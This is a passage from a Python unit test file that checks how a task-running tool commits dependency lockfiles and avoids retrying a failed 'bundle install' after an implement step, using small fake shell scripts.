        files = self.git("show", "--name-only", "--format=", first["head"]).splitlines()
        self.assertEqual(sorted(files), [deps.REQUEST, "package-lock.json"])
        lock = self.git("show", f"{first['head']}:package-lock.json")
        self.assertEqual(json.loads(lock), {"resolved": {"dependencies": {"a": "^1.2.0"}}})
        self.assertNotIn(deps.REQUEST, self.git("ls-tree", "-r", "--name-only", first["head"]).splitlines())

    def test_g7_the_flag_is_saved_before_the_implement_call_and_bundle_is_not_retried_after_it(self):
        (self.repo / ".gitignore").write_text("/.bundle\n")
        (self.repo / "Gemfile").write_text("source 'x'\n")
        (self.repo / "Gemfile.lock").write_text("GEM\n")
        self.git("add", "-A")
        self.git("commit", "-qm", "bundler")
        self.env["DEPS_FAIL_AT"] = "1"  # the first bundle install fails
        # round 1 changes no tracked file: it snapshots the task state and writes an ignored .bundle/config
        self.script("implement-1.sh", f"cat {self.state}/tasks/*/task.json > {self.fake}/state-at-implement-1.json\n"
                                      "mkdir -p .bundle && echo 'BUNDLE_FROZEN: false' > .bundle/config\n")
        self.script("implement-2.sh", "echo 'x = 1' >> calc.py\n")
        rc, r = self.run_task()
        seen = json.loads((self.fake / "state-at-implement-1.json").read_text())
        self.assertTrue(seen["context"].get("implemented"), seen["context"])
        self.assertEqual(self.task_state(r)["rounds"][0]["outcome"], "no changes")
        calls = [c["argv"] for c in logged(self.log)]
        self.assertEqual(calls.count(["bundle", "install"]), 1, calls)  # never again after the implement call
        reasons = [x for e in self.events("dependencies_skipped") for x in e["skipped"]]
        self.assertIn(f"bundle install: {deps.IMPLEMENTED}", reasons)


if __name__ == "__main__":
    unittest.main()
